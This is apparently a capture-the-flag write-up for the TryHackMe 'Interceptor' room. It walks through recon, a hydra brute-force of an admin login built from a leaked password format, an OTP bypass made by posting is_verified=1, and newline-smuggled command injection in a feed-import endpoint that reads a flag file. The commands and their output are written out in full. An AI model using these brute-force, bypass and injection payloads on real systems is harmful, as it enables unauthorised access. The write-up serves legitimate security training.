# [TryHackMe | Interceptor](https://tryhackme.com/room/interceptor) Challenge Room Solution Writeup

### What is the flag value after logging in as admin?

> [!NOTE]
> Note that this may be completed with `Burp Suite` or `cURL`, without much difference in procedure. This guide uses `cURL` to keep everything in the CLI.

Begin by scanning `TARGET_IP` with `nmap`.

```bash
root@ip-ATTACKER_IP:~# nmap -sV -sC -p- TARGET_IP
Starting Nmap 7.94SVN ( https://nmap.org ) at 
Nmap scan report for ip-TARGET_IP.ec2.internal (TARGET_IP)
Host is up (0.00017s latency).
Not shown: 65532 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 d0:5f:43:27:4b:14:f1:d1:41:f0:66:4e:0e:d9:cd:01 (RSA)
|   256 b2:78:8d:8b:88:d4:79:a8:cc:02:45:e8:b9:0e:33:28 (ECDSA)
|_  256 73:fe:50:b5:2e:34:b3:09:b6:e5:a5:e8:9b:c5:80:da (ED25519)
53/tcp open  domain  ISC BIND 9.16.1 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.16.1-Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: MediaHub
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.39 seconds
```

Use `gobuster` to map out the directory structure of the `TARGET_IP` website. 

```yaml
root@ip-ATTACKER_IP:~# gobuster dir --url http://TARGET_IP/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-big.txt -r -x html,php,txt,bak,php.bak,zip,tar,gz,tar.gz --exclude-length 1491
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://TARGET_IP/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-big.txt
[+] Negative Status codes:   404
[+] Exclude Length:          1491
[+] User Agent:              gobuster/3.6
[+] Extensions:              html,txt,tar,php,bak,php.bak,zip,gz,tar.gz
[+] Follow Redirect:         true
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.php                 (Status: 403) [Size: 278]
/.html                (Status: 403) [Size: 278]
/search.php           (Status: 200) [Size: 2874]
/login.php            (Status: 200) [Size: 2874]
/login.php.bak        (Status: 200) [Size: 2038]
/uploads              (Status: 200) [Size: 982]
/header.php           (Status: 200) [Size: 1231]
/assets               (Status: 200) [Size: 2657]
/footer.php           (Status: 200) [Size: 85]
/javascript           (Status: 403) [Size: 278]
/config.php           (Status: 200) [Size: 0]
/dashboard.php        (Status: 200) [Size: 2874]
/otp.php              (Status: 200) [Size: 2874]
/phpmyadmin           (Status: 200) [Size: 14773]
/.php                 (Status: 403) [Size: 278]
/.html                (Status: 403) [Size: 278]
/server-status        (Status: 403) [Size: 277]
/logitech-quickcam_W0QQcatrefZC5QQfbdZ1QQfclZ3QQfposZ95112QQfromZR14QQfrppZ50QQfsclZ1QQfsooZ1QQfsopZ1QQfssZ0QQfstypeZ1QQftrtZ1QQftrvZ1QQftsZ2QQnojsprZyQQpfidZ0QQsaatcZ1QQsacatZQ2d1QQsacqyopZgeQQsacurZ0QQsadisZ200QQsaslopZ1QQsofocusZbsQQsorefinesearchZ1.html (Status: 403) [Size: 277]
Progress: 12738340 / 12738340 (100.00%)
===============================================================
Finished
===============================================================
```

Inspect `login.php.bak` to discover an email (`admin@mediahub.thm`) from which `username=admin` and `domain=mediahub.thm` are derived, the company-wide paassword format (`MediaHub + any year`), and login processing via `api_login.php`.

```php
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/login.php.bak
<?php
include "header.php";

/*
|--------------------------------------------------------------------------
| Developer Note (temporary)
|--------------------------------------------------------------------------
| Admin test account for staging environment
| Email: admin@mediahub.thm
|
| Password policy reminder:
| Admin password follows company format:
| MediaHub + any year
|
| TODO: remove before production deployment
*/
?>

<div class="row justify-content-center">
  <div class="col-md-5">
    <div class="card p-4">

      <h4 class="mb-3">Login</h4>

      <form id="loginForm">
        <input class="form-control mb-3" name="email" placeholder="Email" required>

        <input class="form-control mb-3" name="password" type="password" placeholder="Password" required>

        <button id="btnLogin" class="btn btn-primary w-100" type="submit">
          Login
        </button>
      </form>

      <div id="msg" class="mt-3"></div>

    </div>
  </div>
</div>

<script>
const form = document.getElementById("loginForm");
const msg  = document.getElementById("msg");
const btn  = document.getElementById("btnLogin");

form.addEventListener("submit", async (e) => {
  e.preventDefault();

  msg.innerHTML = `<div class="text-muted">Signing in...</div>`;
  btn.disabled = true;

  const payload = new FormData(form);

  try {
    const res = await fetch("api_login.php", {
      method: "POST",
      body: payload
    });

    const data = await res.json();

    if (!data.ok) {
      msg.innerHTML = `<div class="alert alert-danger py-2 mb-0">${data.error}</div>`;
      btn.disabled = false;
      return;
    }

    msg.innerHTML = `<div class="alert alert-success py-2 mb-0">${data.message}</div>`;
    setTimeout(() => window.location = data.redirect, 400);

  } catch (err) {
    msg.innerHTML = `<div class="alert alert-danger py-2 mb-0">Something went wrong.</div>`;
    btn.disabled = false;
  }
});
</script>
```

Update `/etc/hosts`.

```bash
root@ip-ATTACKER_IP:~# echo 'TARGET_IP mediahub.thm' >> /etc/hosts
```

Use `crunch` to generate a wordlist given the password format, then run `hydra` to brute-force the `admin@mediahub.thm` login against `/api_login.php` to discover the valid credential pair `email=admin@mediahub.thm&password=MediaHub2026`.

```bash
root@ip-ATTACKER_IP:~# crunch 12 12 0123456789 -t MediaHub%%%% -o wordlist.txt
Crunch will now generate the following amount of data: 130000 bytes
0 MB
0 GB
0 TB
0 PB
Crunch will now generate the following number of lines: 10000 

crunch: 100% completed generating output
root@ip-ATTACKER_IP:~# hydra -l admin@mediahub.thm -P wordlist.txt mediahub.thm http-post-form "/api_login.php:email=^USER^&password=^PASS^:F=Invalid credentials."
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 
[DATA] max 16 tasks per 1 server, overall 16 tasks, 10000 login tries (l:1/p:10000), ~625 tries per task
[DATA] attacking http-post-form://mediahub.thm:80/api_login.php:email=^USER^&password=^PASS^:F=Invalid credentials.
[80][http-post-form] host: mediahub.thm   login: admin@mediahub.thm   password: MediaHub2026
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 
```

Try logging in using these credentials to discover a redirect to `/otp.php`. 

```http
root@ip-ATTACKER_IP:~# curl -c cookies.txt -iX POST http://mediahub.thm/api_login.php -d 'email=admin@mediahub.thm&password=MediaHub2026'
HTTP/1.1 200 OK
Date: 
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=p25a6ecpvbvuiu1tb2a0fv2hi6; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Length: 73
Content-Type: application/json

{"ok":true,"message":"Login success. OTP required.","redirect":"otp.php"}
```

Inspect `/otp.php` to discover two factor authentication via a 6 digit one-time password (OTP) verification. 

```html
root@ip-ATTACKER_IP:~# curl -b cookies.txt -sX GET http://mediahub.thm/otp.php | sed '/<style\b/,/<\/style>/d'

<!DOCTYPE html>
<html lang="en">
<head>

<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">

<title>MediaHub</title>

<link href="/assets/bootstrap.min.css" rel="stylesheet">
<link href="/style.css" rel="stylesheet">


</head>

<body>

<nav class="navbar navbar-expand-lg navbar-dark">
<div class="container">

<a class="navbar-brand" href="dashboard.php">
MediaHub
</a>

<button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navMenu">
<span class="navbar-toggler-icon"></span>
</button>

<div class="collapse navbar-collapse" id="navMenu">

<ul class="navbar-nav ms-auto">


<li class="nav-item">
<a class="nav-link" href="login.php">
Login
</a>
</li>


</ul>

</div>
</div>
</nav>

<div class="container mt-4">
<div class="row justify-content-center">
  <div class="col-md-5">
    <div class="card p-4">

      <h4 class="mb-1">Two Factor Verification</h4>
      <p class="text-muted mb-4">
        Enter the 6 digit OTP to finish signing in.
      </p>

      <form id="otpForm">

        <input
          class="form-control mb-3"
          name="otp"
          placeholder="123456"
          maxlength="6"
          inputmode="numeric"
          pattern="\d{6}"
          required
          autofocus
        >

        <button id="btnVerify" class="btn btn-success w-100" type="submit">
          Verify
        </button>

      </form>

      <div id="msg" class="mt-3"></div>

    </div>
  </div>
</div>

<script>
const form = document.getElementById("otpForm");
const msg  = document.getElementById("msg");
const btn  = document.getElementById("btnVerify");

form.addEventListener("submit", async (e) => {
  e.preventDefault();

  msg.innerHTML = `<div class="text-muted">Verifying...</div>`;
  btn.disabled = true;

  const payload = new FormData(form);

  try {
    const res = await fetch("verify_otp.php", {
      method: "POST",
      body: payload
    });

    const data = await res.json();

    // UI: show only message/error on DOM
    if (!data.ok) {
      msg.innerHTML = `<div class="alert alert-danger py-2 mb-0">${data.error}</div>`;
      btn.disabled = false;
      return;
    }

    msg.innerHTML = `<div class="alert alert-success py-2 mb-0">${data.message}</div>`;

    setTimeout(() => {
      window.location = "dashboard.php";
    }, 700);

  } catch (err) {
    msg.innerHTML = `<div class="alert alert-danger py-2 mb-0">Something went wrong.</div>`;
    btn.disabled = false;
  }
});
</script>

</div>

<script src="/assets/bootstrap.bundle.min.js"></script>

</body>
</html>
```

Inspect `/verify_otp.php` to discover an exposed `is_verified` flag, and with it, a potential mass assignment/improper input validation vulnerability.

```bash
root@ip-ATTACKER_IP:~# curl -b cookies.txt -X GET http://mediahub.thm/verify_otp.php
{"ok":false,"error":"Invalid OTP. Try again.","is_verified":false}
```

Submitting `is_verified=1` appears to bypass the OTP.

```http
root@ip-ATTACKER_IP:~# curl -b cookies.txt -iX POST http://mediahub.thm/verify_otp.php -d 'is_verified=1'
HTTP/1.1 200 OK
Date: 
Server: Apache/2.4.41 (Ubuntu)
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Length: 52
Content-Type: application/json

{"ok":true,"message":"OTP verified. Redirecting..."}
```

Inspect `/dashboard.php` to verify a successful login as the `admin` profile with `role=admin` and `"is_verified":true`. Discover functionalities of media search via `/search.php`, profile avatar upload via `/upload_profile.php` with parameter `name="avatar"` and file restrictions of `.jpg`, `.jpeg`, `.png`, and `.gif`, and RSS/Atom feed URL fetch via `/import_feed_api.php`.

```html
root@ip-ATTACKER_IP:~# curl -b cookies.txt -sX GET http://mediahub.thm/dashboard.php | sed '/<style\b/,/<\/style>/d'

<!DOCTYPE html>
<html lang="en">
<head>

<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">

<title>MediaHub</title>

<link href="/assets/bootstrap.min.css" rel="stylesheet">
<link href="/style.css" rel="stylesheet">


</head>

<body>

<nav class="navbar navbar-expand-lg navbar-dark">
<div class="container">

<a class="navbar-brand" href="dashboard.php">
MediaHub
</a>

<button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navMenu">
<span class="navbar-toggler-icon"></span>
</button>

<div class="collapse navbar-collapse" id="navMenu">

<ul class="navbar-nav ms-auto">


<li class="nav-item">
<a class="nav-link" href="dashboard.php">
Dashboard
</a>
</li>

<li class="nav-item">
<a class="nav-link" href="search.php">
Search Media
</a>
</li>

<li class="nav-item">
<a class="nav-link text-warning" href="logout.php">
Logout
</a>
</li>


</ul>

</div>
</div>
</nav>

<div class="container mt-4">
<div style="
position:fixed;
top:15px;
left:50%;
transform:translateX(-50%);
background:#16a34a;
color:white;
padding:8px 18px;
border-radius:8px;
font-size:14px;
font-weight:600;
box-shadow:0 8px 20px rgba(0,0,0,0.4);
z-index:9999;
">
Flag: THM{ADMIN_ACCESS_USING_BURP}
</div>

<div class="row g-3">

  <!-- LEFT: Profile -->
  <div class="col-lg-4">
    <div class="card p-4">
      <h4 class="mb-3">Profile</h4>

      <div class="d-flex align-items-center gap-3">
        <img
          src="uploads/avatar_1_79703589010e3b8f.png"
          width="140"
          height="140"
          class="rounded-circle"
          style="object-fit:cover;border:2px solid rgba(255,255,255,0.2);"
          alt="Profile picture"
        >

        <div>
          <div class="fw-bold">admin@mediahub.thm</div>
          <div class="text-white-50 small">Role: admin</div>
          <div class="text-white-50 small">Verified: Yes</div>
        </div>
      </div>

      <hr class="border-secondary">

      <div class="d-grid gap-2">
        <a class="btn btn-outline-light" href="search.php">Search Media</a>
        <a class="btn btn-light" href="logout.php">Logout</a>
      </div>
    </div>
  </div>

  <!-- RIGHT: Actions -->
  <div class="col-lg-8">

    <!-- Upload profile picture -->
    <div class="card p-4 mb-3">
      <h4 class="mb-2">Change Profile Picture</h4>
      <div class="text-white-50 mb-3">
        Upload a JPG, PNG, or GIF. Saved inside the uploads folder.
      </div>

      <form method="POST" action="upload_profile.php" enctype="multipart/form-data">
        <input class="form-control mb-3" type="file" name="avatar" accept=".jpg,.jpeg,.png,.gif" required>
        <button class="btn btn-success">Upload</button>
      </form>

          </div>

    <!-- Import feed (AJAX) -->
    <div class="card p-4">
      <h4 class="mb-2" data-bs-toggle="tooltip" data-bs-placement="right" title="Flag: THM{ADMIN_ACCESS_USING_BURP}">
  Import Feed
</h4>
      <p class="text-white-50 mb-3">
        Paste a valid RSS/Atom feed URL. The server fetches it and returns the raw output.
        If the server has no internet, you’ll see: <b>Internet not connected.</b>
      </p>

      <div class="d-flex gap-2 flex-wrap">
        <input id="feedUrl" class="form-control" placeholder="https://example.com/feed.xml" style="min-width:280px;">
        <button id="btnFetch" class="btn btn-primary">Fetch Feed</button>
      </div>

      <div id="feedMsg" class="mt-3"></div>
      <div id="feedResults" class="mt-3"></div>
    </div>

  </div>
</div>

<script>
const feedUrl = document.getElementById("feedUrl");

const btnFetch = document.getElementById("btnFetch");
const feedMsg = document.getElementById("feedMsg");
const feedResults = document.getElementById("feedResults");

btnFetch.addEventListener("click", async () => {
  const url1 = (feedUrl.value || "").trim();
	const url = url1.replace(/[;&|]/g, '');
  feedMsg.innerHTML = `<div class="text-muted">Fetching...</div>`;
  feedResults.innerHTML = ``;

  if (!url) {
    feedMsg.innerHTML = `<div class="alert alert-danger py-2 mb-0">Please enter a feed URL.</div>`;
    return;
  }

  btnFetch.disabled = true;

  try {
    const fd = new FormData();
    fd.append("url", url);

    const res = await fetch("import_feed_api.php", {
      method: "POST",
      body: fd
    });

    const data = await res.json();

    if (!data.ok) {
      // show only message, but still allow debugging output if present
      let extra = "";
      if (data.cmd_output) {
        extra = `<div class="mt-2 p-3 rounded" style="background:#111827;font-family:monospace;white-space:pre-wrap;">${escapeHtml(data.cmd_output)}</div>`;
      }

      feedMsg.innerHTML = `<div class="alert alert-danger py-2 mb-0">${escapeHtml(data.error || "Failed")}</div>${extra}`;
      btnFetch.disabled = false;
      return;
    }

    feedMsg.innerHTML = `<div class="alert alert-success py-2 mb-0">${escapeHtml(data.message || "Done")}</div>`;

    // raw terminal curl output
    const out = data.cmd_output || "";
    feedResults.innerHTML = `
      <div class="p-3 rounded" style="background:#111827;font-family:monospace;white-space:pre-wrap;">
        ${escapeHtml(out)}
      </div>
    `;

  } catch (e) {
    feedMsg.innerHTML = `<div class="alert alert-danger py-2 mb-0">Something went wrong.</div>`;
  } finally {
    btnFetch.disabled = false;
  }
});

function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, m => ({
    "&":"&amp;","<":"&lt;",">":"&gt;","\"":"&quot;","'":"&#39;"
  }[m]));
}
</script>

</div>

<script src="/assets/bootstrap.bundle.min.js"></script>

</body>
</html>
```

The captured flag is **THM{ADMIN_ACCESS_USING_BURP}**.

### What is the value of /var/www/user.txt?

Inspect `/import_feed_api.php` to discover nothing.

```bash
root@ip-ATTACKER_IP:~# curl -b cookies.txt -X GET http://mediahub.thm/import_feed_api.php
{"ok":false,"error":"URL required"}
```

Returning to `/dashboard.php`, it exposes a client-side filter to `/import_feed_api.php` which removes `;`, `&`, and `|` (command line separators), however this may be bypassed with Bash ANSI-C quoting to create payloads such as `$'url=http://0.0.0.0/\nwhoami'`. This is a potential RCE vulnerability, test it out (note the output is heavily filtered to remove any uncessessary `html` output).

```bash
root@ip-ATTACKER_IP:~# curl -b cookies.txt -sX POST http://mediahub.thm/import_feed_api.php --data-urlencode $'url=http://0.0.0.0/\nwhoami' | jq -r '.cmd_output' | sed '1,/<\/body>/d'
</html>www-data
```

The payload successfully executed and returned `www-data`. Read the flag. 

```bash
root@ip-ATTACKER_IP:~# curl -b cookies.txt -sX POST http://mediahub.thm/import_feed_api.php --data-urlencode $'url=http://0.0.0.0/\ncat /var/www/user.txt' | jq -r '.cmd_output' | sed '1,/<\/body>/d'
</html>THM{SYSTEM_PWNED_SUCCESSFULLY}
```

The captured flag is **THM{SYSTEM_PWNED_SUCCESSFULLY}**.